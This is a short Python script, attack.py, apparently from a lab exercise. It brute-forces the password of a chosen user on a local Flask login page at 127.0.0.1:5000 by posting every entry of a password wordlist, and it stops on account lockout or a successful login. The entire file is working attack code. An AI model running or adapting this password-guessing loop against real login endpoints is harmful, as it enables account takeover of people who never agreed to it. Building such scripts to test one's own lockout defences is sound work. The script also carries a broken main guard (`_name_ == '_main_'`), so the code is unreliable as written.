import requests
import sys

# URL of your Flask login page
LOGIN_URL = 'http://127.0.0.1:5000/login'

def attack(username, wordlist_file):
    print(f"Starting attack on user: {username}\n")

    try:
        with open(wordlist_file, 'r') as file:
            passwords = file.readlines()
    except FileNotFoundError:
        print(f"Error: Could not find {wordlist_file}")
        return

    for password in passwords:
        password = password.strip() # Remove the invisible newline character
        print(f"Trying: {password}")

        # Data to send in the POST request (just like typing it in the HTML form)
        data = {
            'username': username,
            'password': password
        }

        try:
            # Send the request to your local server
            response = requests.post(LOGIN_URL, data=data)

            # Check the response text to see what happened
            if "Account locked" in response.text:
                print("\n[!] Account locked. Stopping attack.")
                break
            elif "Invalid credentials" not in response.text:
                # If it doesn't say invalid or locked, it means we got through to the OTP page!
                print(f"\n[+] SUCCESS! Password found: {password}")
                break
                
        except requests.exceptions.RequestException as e:
            print(f"Connection error: Make sure your Flask server is running! Error: {e}")
            break

if _name_ == '_main_':
    # This checks if you provided a username when running the script
    if len(sys.argv) != 2:
        print("Usage: python attack.py <username>")
    else:
        target_user = sys.argv[1]
        attack(target_user, 'passwords.txt')